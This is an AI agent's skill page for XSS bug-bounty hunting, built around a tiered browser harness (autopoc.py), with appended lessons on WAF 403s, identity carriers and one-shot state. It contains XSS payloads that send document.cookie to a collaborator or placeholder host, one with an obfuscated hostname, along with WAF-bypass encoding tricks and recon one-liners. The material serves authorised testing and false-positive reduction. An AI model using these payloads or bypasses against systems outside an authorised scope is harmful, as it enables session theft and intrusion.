---
name: xss_hunter
description: Zero-false-positive XSS hunting skill. Finds ONLY bugs that can be proved in a real browser, in the target origin, with arbitrary-JS execution. All other 'fi...
---

> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

# 🚨 ZERO FALSE-POSITIVE GATE — single rule that overrides everything

> **Only one thing can become a finding: a payload that, when loaded in the target
> URL in a real headless browser, executes arbitrary JavaScript in the target
> origin, and is captured by `autopoc.py` with `verdict=PASS`.**

Everything else — reflection in HTML, a sink in source, a grep hit, a frame in
DevTools, a hand-typed `alert(1)`, a screenshot from a friend of a friend — is **not
a finding** and never becomes a report. The state machine below kills all of it.

The skill exists to make false positives *impossible by construction*. It does
this by attaching the `autopoc.py` harness to every claim and refusing to
escalate beyond the tier the harness returns.

---

# PART 1 — The state machine (only path to "finding")

A finding climbs 5 tiers. **At every tier there is exactly one outcome:
PASS or KILL.** No "pending", no "investigate later", no "moved to next round".

```
Tier 0  PASS  payload survives URL/header/POST without normalization-by-server
Tier 1  PASS  payload survives in HTTP response body OR live DOM
Tier 2  PASS  benign marker handler RAN (window.__xss === 1) → DOM sink reached
Tier 3  PASS  document.domain readback == target origin (not attacker/sandbox)
Tier 4  PASS  arbitrary JS payload EVAL/EXEC ran under CSP/WAF observation
   ▲
   └── at ANY tier FAIL or INCONCLUSIVE → KILL (no report, no discussion)
```

If tier 4 PASS is not produced by `autopoc.py`, no report is written.

---

# PART 2 — autopoc.py — the only allow-listed PoC harness

This script is bundled in `Templates/autopoc.py`. It is the **only** way a claim
may be marked "executed in target origin". Every report references its JSON output
and its screenshot filename.

Run signature:

```
python Templates/autopoc.py \
    --url "https://target/page?q=PAYLOAD" \
    --target-origin target.com \
    --payload-class onerror/event/attr/js \
    --cookies cookies.json \
    --out-dir ./poc
```

It will, in ONE real headless browser session:

1. Probe CSP (header + meta), report permitted script sources.
2. Probe WAF (probe a known-bad string; capture 403/blocked-page fingerprint).
3. Build a Tier-2 marker payload (`<img src=x onerror="window.__xss=1;window.__xss_domain=document.domain">`).
4. Build a Tier-3 readback payload (same onerror, but writes to `data-xssproof`).
5. Build a Tier-4 exec payload (`<img src=x onerror="fetch('//'+atob('Y29sbGF...').slice(2)+'/?c='+document.cookie)">` or `;eval(...)`).
6. Visit the URL up to 6 times (one per payload class + replay).
7. Save screenshot, full-page HTML, HAR, console log, network log, CSP state.
8. Output ONE JSON verdict on stdout.

Output JSON contract:

```json
{
  "verdict": "PASS|KILL|INCONCLUSIVE",
  "tier_reached": 0|1|2|3|4,
  "target_origin": "target.com",
  "executed_origin": "target.com or attacker or empty",
  "csp": {"effective-directives": ["script-src 'self'"], "unsafe-eval": false},
  "waf": {"detected": true, "vendor": "cloudflare", "block_status": 403},
  "evidence": {
    "screenshot": "poc/screenshot.png",
    "html": "poc/page.html",
    "har": "poc/page.har",
    "console": "poc/console.log",
    "network": "poc/network.log"
  },
  "payload_used": "<img src=x onerror=...>",
  "kill_reason": "no reflection / sink never reached / CSP block / sandbox / etc.",
  "ts": "ISO timestamp"
}
```

**Report rule:** report only if `verdict == "PASS"`, `tier_reached == 4`,
`executed_origin == target_origin`, `unsafe-eval != true` (without explaining
why the bypass is *real*).

---

# PART 3 — Mandatory JS recon before any payload

Tier 0 requires the URL to carry a payload *that the server does not normalize
away before responding*. Tier 1 requires the payload to actually be present in
HTTP or DOM. Both are vacuous without first understanding how the app's
client-side code handles user input.

**Rule:** before running `autopoc.py`, build a taint map of the candidate URL.
The map is at minimum:

```
URL  ?param=…  →  app.js:line  →  sink:?  →  reaches DOM?:Y/N  →  sanitizers:?
```

If any link in this chain is unknown, the tier-1 PASS cannot be claimed even
if the body reflects. Use the JS-recon section (inherited unchanged from the
prior skill, see `References/js-recon.md`) to fill in unknowns.

The state machine REJECTS any finding that cites tier-1 reflection alone.

---

# PART 4 — Anti-autopilot checklist (run before reporting)

A finding will be rejected at submission if ANY of the following are true:

- [ ] **Tier-2 PASS** was not observed in headless browser (not from the harness).
- [ ] **`executed_origin != target_origin`** in the JSON verdict (means exploit ran in attacker iframe / sandbox / popup, not in the target).
- [ ] Payload reflects in an HTML **attribute** but the attribute is *not* an event handler or `href/src/javascript:` scheme — attribute-context reflection without sink proof is **not XSS**.
- [ ] Payload is inside `<template>`, a comment, a JSON string, a `<noscript>` block, or a `<script type="text/plain">` block — these are inert.
- [ ] App is React/Vue/Angular and you are citing raw text-node reflection — frameworks auto-escape; raw text reflection is not XSS.
- [ ] DevTools console output of `alert(1)` was achieved by hand-typing, not loaded via the URL.
- [ ] CSP is `script-src 'self'` strict *and* you have no nonce/hash bypass proof AND no `unsafe-eval` route — the payload class is impossible under the deployed CSP.
- [ ] WAF blocks the probe payload and you never tried the bypass → not a finding, a misconfiguration at best.
- [ ] You cite a grep hit from `innerHTML` in jQuery/Sizzle or vendor code without showing the attacker-controlled source path.
- [ ] The screen-shot shows a URL bar pointing at `view-source:` or `data:` instead of `https://target/…`.
- [ ] The same URL loaded WITHOUT the payload produces the same Tier-2 marker result (means the marker isn't reaching a sink — it's pollution from elsewhere).

Any unchecked box → KILL.

---

# PART 5 — Multiple paths to "real XSS"

Even when a real XSS exists, it usually lives behind one of these
non-trivial primitives. Pick the right one for the class.

## 5.1 — Reflected, parameter-driven
```
Tier 2: ?q=<img src=x onerror="window.__xss=1">
         → real browser, real handler ran, window.__xss === 1
Tier 4:  ?q=<img src=x onerror="(new Image).src='//collab/?c='+document.cookie">
         → collab receives the request → PASS
```

## 5.2 — Reflected, JSON-string context
```
Response: {"q": "<PAYLOAD>"}
Tier 2:  ?q=</script><img src=x onerror="window.__xss=1">
Tier 4:  ?q=</script><img src=x onerror="fetch('/anything?'+document.cookie)">
```
A second-order eval (a script tag later reads the JSON) is required; if absent, kill.

## 5.3 — DOM, hash-based router
```
Tier 2:  /page#<img src=x onerror="window.__xss=1">
Tier 4:  /page#<img src=x onerror="fetch('//collab/?c='+document.cookie)">
```
The router must render the hash into HTML *after* the page is loaded. If
rendering is escaped or sanitized, kill.

## 5.4 — postMessage-based DOM
```
Parent frame posts: {action:"render", html: payload}
Tier 2 payload: window.addEventListener('message', e => { document.body.innerHTML = e.data.html })
Tier 4: same with eval/exfiltration.
```
Hunting: `autopoc.py --post-message '{"action":"render","html":"<img src=x onerror=..."}'`

## 5.5 — File upload + extension
- SVG with embedded `<script>` — only XSS if the SVG is served from the
  target origin and rendered inline (not downloaded).

## 5.6 — JS-string template literal
- Backticks rendering of attacker data into `document.title`/`innerHTML`.

## 5.7 — DOM Clobbering 2.0 + prototype-pollution gadgets
- Triggers only with chained gadget — usually the chain is brittle; do not
  claim unless all gadgets verified in same browser session.

## 5.8 — Stored
- The only difference is the storage path. **Tier 2 must still run in the
  browser session that loaded the page that a *victim* would load.** A
  screenshot from your own session is not sufficient if the storage triggers
  in someone else's view.

## 5.9 — Blind
- Use `autopoc.py --blind-collab https://your.xss.ht`. Required because you
  cannot drive a victim session.

---

# PART 6 — Severity rubric (only after PASS at tier 4)

```
Tier 4 PASS  →  decide severity by IMPACT CLASS:

P1 (CVSS 9.x):  Stored XSS → staff / admin panel → arbitrary code as the admin
P1 (CVSS 8.x):  Reflected/DOM XSS → pre-auth, on a portal/auth host
P1 (CVSS 8.x):  Stored XSS → cross-tenant → other users execute arbitrary code
P2 (CVSS 7.x):  Reflected/DOM XSS → user click on attacker link → arbitrary code
P2 (CVSS 7.x):  Blind XSS → admin panel
P3 (CVSS 5.x):  Self-XSS (without chain) → informational
P4 (CVSS 3.x):  CSP *report only* (no XSS confirmed) → config issue
```

If tier 4 PASS'd but impact is Self-XSS-without-chain, it is **NOT P2** —
it is P3 (or N/A in kill-list §1). Do not inflate.

---

# PART 7 — When the model thinks it has an XSS, the harness judges it

> The model's claim ("I see <img> in the response body, this is XSS") is **not
> authoritative**. `autopoc.py`'s JSON verdict is authoritative. The submitter
> pastes the JSON output into the report; nothing else is accepted.

Disagreement between the model's intuition and the harness:
- Harness says KILL, model says PASS → KILL wins. Always.
- Model says KILL, harness says PASS → still need a human re-run before submit.

---

# PART 8 — Operational rules for this skill

- **Speed:** Tier 4 PASS with one screenshot + one HAR + one screenshot of
  the URL bar is enough; do not run beyond what is needed.
- **No automation-only findings:** if a scanner (Dalfox/XSStrike) flags a
  reflection, run autopoc on it — scanner output is treated as **input to
  tier 0**, not as an XSS.
- **Three strikes per URL:** if Tier 2 fails three times, KILL. Move on.
- **CSP bypass:** see `Playbooks/csp-bypass.md`. Re-run tier 2-4 after
  every bypass attempt — bypassed-but-inert payloads are still KILL.
- **WAF bypass:** see `Playbooks/waf-bypass.md`. Re-run tier 2-4.
- **No "we'll find the chain later"** — chain components must be present
  in the same browser session before submitting.

---

# PART 9 — Auto-discovery hooks (optional but powerful)

Use only as the *first* pass to generate candidate URLs:

```bash
# Find every URL with a query parameter across the target's live host
echo "$TARGET" | waybackurls | grep -E '\?[^=]+=' | sort -u > $TARGET.reflections.txt
# OR
echo "$TARGET" | gau --subs | grep -E '\?[^=]+=' | sort -u > $TARGET.reflections.txt
# OR crawl with katana
katana -u "https://$TARGET" -jc -d 5 -silent | grep -E '\?[^=]+=' | sort -u > $TARGET.reflections.txt
```

Then batch through autopoc.py:

```python
import json, subprocess, sys
results = []
for url in open(sys.argv[1]):
    url = url.strip()
    j = json.loads(subprocess.check_output(
        ["python", "Templates/autopoc.py", "--url", url, "--target-origin", sys.argv[2]],
        stderr=subprocess.DEVNULL))
    if j["verdict"] == "PASS" and j["tier_reached"] == 4:
        print(f"[!!] {url} → {j}")
        results.append(url)

print(f"\n{len(results)} confirmed XSS across {sum(1 for _ in open(sys.argv[1]))} URLs")
```

**Output of this script is a real finding-list.** Empty output = no XSS = no report.

---

# PART 10 — Templates index

- `Templates/autopoc.py` — the *only* allow-listed PoC harness (see PART 2).
- `Templates/cookies_template.py` — convert Cookie-Editor JSON to Playwright.
- `Templates/enum_xss.py` — DEPRECATED. Use `autopoc.py` directly per URL.

---

# PART 11 — Playbooks index (inherited)

- `Playbooks/dom-xss.md`, `reflected-xss.md`, `stored-xss.md`, `blind-xss.md`
- `Playbooks/waf-bypass.md`, `csp-bypass.md`
- `Playbooks/windows-vectors.md`

---

# PART 12 — References (inherited)

- `References/payload-arsenal.md`
- `References/source-sink-matrix.md`
- `References/disclosed-report-patterns.md`
- `References/js-recon.md`

---

# Starting protocol

The skill begins with **the harness first**. When activated, the model is to
produce, in this order:

1. **`autopoc.py --help`** to confirm the harness is callable.
2. **One run** against a guaranteed-inert target (e.g. `https://example.com/`)
   to confirm Tier-0/1 doesn't false-positive.
3. **Per-URL eval** against any candidate URL.
4. **Severity** only after `verdict=PASS`.

If steps 1-2 don't both succeed, the user is told "harness unavailable,
hunting paused" — *no tier escalation without the harness*.


<!-- 2026-11 cross-cutting lessons (appended by a mobile-CIAM programme session) -->

---

## Cross-cutting lessons — 2026-11 (CIAM / gateway auth-surface session)

**An empty-body `403` from an API gateway is an input-filter rejection, not an authentication verdict.** Gateways
run input filters that reject malformed header values (a non-numeric id, the literal string `None` from a failed
variable interpolation, a missing version header) with `403 Access Denied` and an empty body. That is a *filter*
rejection, not the origin's auth result. **Re-run the identical request on a brand-new cookie jar with a brand-new
throwaway account before drawing any conclusion from a 403.** A header you blamed for the 403 may be irrelevant —
the same request succeeded with it, without it, and with two different values of it.

**Never reuse one cookie jar across probes.** A shared `requests.Session` carries the previous principal's session
cookie, so the same request can flip between `200` / `401` / `403` depending only on what ran before it. One fresh
jar per probe. Attach a session deliberately, and only for the control probe that is *meant* to have one.

**Where the identity travels is a separate axis from what the identity is.** A server may read the subject id from a
raw HTTP header while the shipped client sends the same value as a query parameter (or the reverse). Test the value
in every plausible carrier — header, query, body, path — before concluding an endpoint is closed. Copying the
client's request shape is not the same as reproducing what the server actually reads; on one real CIAM the client's
query-parameter form returned `401` while moving the identical value into a header returned `200` with the
victim's id bound into the response.

**One-shot server state creates false negatives.** If the resource is one-shot per identity, your own earlier probe
consumed the slot and the next identical request now fails. Re-verify every "blocked" result against a fresh,
reporter-created account.

**Prove the state change, not the `200`.** Show the victim's own identical request being refused afterwards
(`ALREADY_EXISTS` / `ERR_*_ALREADY_*`); that is what turns "I got a 200" into "I wrote state owned by another
principal", which is a real integrity impact and survives triage.

**Never let a blocked final step inflate the severity.** If the obvious next step of a chain (a vendor attestation,
a signature, an approval) cannot be completed from your network, say **"this step was not completed and is not
claimed"**, describe exactly what blocked it, and score the severity on what you actually proved. An overclaimed
chain gets the whole report closed — including the parts you genuinely did prove.

**For this skill specifically:** the same filter trap applies to reflection tests — an empty-body `403` can be
the WAF, not the app. Confirm a WAF verdict by reproducing it on a known-harmless payload.

## General lessons (2026-11-04 - CIAM stateless-identity session)

General, target-agnostic rules distilled from a deep mobile-CIAM hunt. They apply to any programme; the identifiers in the lessons are placeholders.

### L-CARRIER - The carrier of an identity matters more than its value

The same id in a header and in a query parameter can produce completely different verdicts
(`200` vs `401`) because the server reads one and ignores the other. Read the client's interface
annotations (Retrofit `@Header` vs `@Query`) to learn what the server actually reads, and test
**every** plausible carrier - header, query, body, path - before concluding an endpoint is closed.

Corollary: when a client sends an unauthenticated, attacker-chosen identifier in a header on a
public flow, that is a **finding surface**, not a broken app - the server is trusting a
client-supplied principal. Copying the shipped client's request shape is not the same as
reproducing what the server actually reads.

### L-EVID - Keep the evidence in the project, not in a temp transcript

Raw output written to a task's temporary output file can vanish mid-session, leaving you citing a
file that no longer exists. Redirect every long-running probe's output straight into a project
log (`> name.log`), and keep a checker that asserts **every path cited in the report exists**
before you send it. A report citing a missing file gets closed as unreproducible, and the
reproduction steps go with it.

---

### L-RESPSINK — A query-parameter sweep CANNOT reach a sink fed by a server response

A 456-real-browser-load DOM XSS sweep over `?param=` payloads proved 0 executions - and the
page's only HTML injection was fed by a **POST response body**, which no query-parameter load
can reach. `element.html("We've got your results: <strong>" + response.uuid + "</strong>")`
never sees a URL, so a URL sweep is structurally incapable of testing it.

**Enumerate the sinks first, then ask what feeds each one; only then choose the payloads.**
Classify every sink by its source:
- URL / query / fragment / referrer -> sweep with URL payloads
- **server response body -> poison the RESPONSE** (POST/PUT bodies, JSON fields, API replies)
- websocket / SSE frame -> drive the socket
- third-party script / iframe -> out of your control

For response-fed sinks the test is: can the attacker influence the field the server sends back?
Ably's `POST /debug-result` answers `{"uuid":"<16 hex>"}` — a random value the attacker cannot
influence, so the sink is safe even though it is a genuine `.html()`. Ten hostile request bodies
(all fields poisoned) established that no field of the response is attacker-controlled.

Related: a **partial fix leaves a sibling path open**. Ably's Rails form handler escaped every
per-field error with `textContent` but passed the top-level `response.message` to the same
unescaped `.html()` sink. When you find one escaped sink in a file, read every other sink in it.

## Session lessons (appended 2026-11-05 — WAF-blocked injection sweep)

### L-WAF403 — A WAF 403 on your payload is NOT a verdict, in either direction

This is the single most common false conclusion in injection testing. A web application firewall
that rejects SQL-shaped or script-shaped input returns a **403 block page** that often *mentions*
the thing it blocked ("a SQL command", "malformed data"). That page is a **filter rejection**,
and it tells you nothing about whether the payload is dangerous behind the filter.

- **It does not prove safety.** The WAF may be missing an encoding, a case variant, a unicode
  escape, a comment syntax, or a parameter the rule does not cover.
- **It does not prove vulnerability.** There is no injection here — a firewall blocked it.
- **The block page is not evidence for the report.** Quoting a WAF block page in a report reads
  to a triager as "the tester saw an error page and wrote it up". Never quote one.

What to do instead:

1. **Re-test through the transforms the WAF usually misses**: double URL-encoding, unicode /
   overlong encodings, mixed case, inline comments, alternative whitespace, and the same payload
   split across two parameters.
2. **Compare against a baseline** for the same endpoint. A response that is identical in status,
   length and body to the control request is a *filter* verdict. A response that differs in
   body, errors differently, or takes a different amount of time is a *lead* worth digging into.
3. **Assert on the response body, never on the status code.** A `500` is a lead, not a finding —
   open it and look for a query fragment, a stack trace, or a changed row count. A `200` is a
   lead too — a `200` with an empty list is not a data read.

### L-WAFREF — Record the reflection context, not just that a value is reflected

If a parameter's value comes back in the page, the length of the response changes with the
payload. That is a cheap way to find live reflection points, and it also separates routes:

- **reflected** (length varies with the payload) — the value reaches the response;
- **not reflected** (length constant for every value) — the value is consumed server-side and
  never rendered, e.g. it is used to look up state and the result is a fixed page.

Knowing which is which prevents two silly outcomes: chasing a reflection that is not there, and
reporting a reflection that is only in a `canonical`/`og:url` meta tag, which is escaped and
therefore not a bug.

### L-WAFSIG — Compare response signatures, not response bodies, at scale

For a sweep of dozens of payloads across a dozen endpoints, the efficient unit of comparison is
a **signature** — `(status, content-type, length)` — plus a marker scan for error/injection
keywords. Print only the rows whose signature differs from that endpoint's baseline. This keeps
a large sweep readable, and it makes the "everything came back identical to the control" result
obvious, which is itself a finding worth recording as a clean negative.

---

## General lessons (2026-11-05 - vendor-RP-gated CIAM escalation session)

### L-ONESHOT - A second attempt failing does not mean the first one succeeded

When a flow is one-shot per principal (a registration slot, a nonce, a challenge, a
verification code), the *second* call legitimately fails with an "already used / already
registered / expired" style error - **even when the first call did nothing at all**. Reading
that second error as proof that the first call succeeded is the single easiest way to report
a takeover that never happened.

Before claiming a state change from a second-call error:
- re-read the first call's response and confirm it actually reported success;
- confirm the state changed for a **principal you own** and that you can observe the change
  from a **fresh** session, a fresh cookie jar, and a fresh token;
- prove the same error does NOT appear after a deliberately failed first attempt (this is the
  control that separates "it worked" from "the slot is simply consumed by the attempt").

If the control fails, the second-call error proves only that the slot was spent, nothing more.

### L-SHAPE - "The same error for every id" is usually a broken request shape

A differential that returns one identical error for your own id, another tenant's id and a
non-existent id is very often **not** a negative result - it is a request that never parsed.
GraphQL input types with several non-null fields, REST endpoints with a required path
segment, and SDK payloads with a required envelope all produce exactly this signature.

Before reading a differential, resolve the **exact** input shape from the client itself
(Apollo/GraphQL generated model classes, Retrofit method signatures, OpenAPI schemas) and
replay with every required field present. Then re-run the three-way differential. Only a
differential taken with a shape the real client uses is evidence.

The same discipline applies in reverse: a finding that was parked on a bad shape should be
re-tested before it is closed.

### L-COOKIE - The session cookie is part of the credential


> Page cut at 24000 characters. The full text is in the sandbox at `/workspace/eva-skills/xss_hunter.md` (99711 characters).
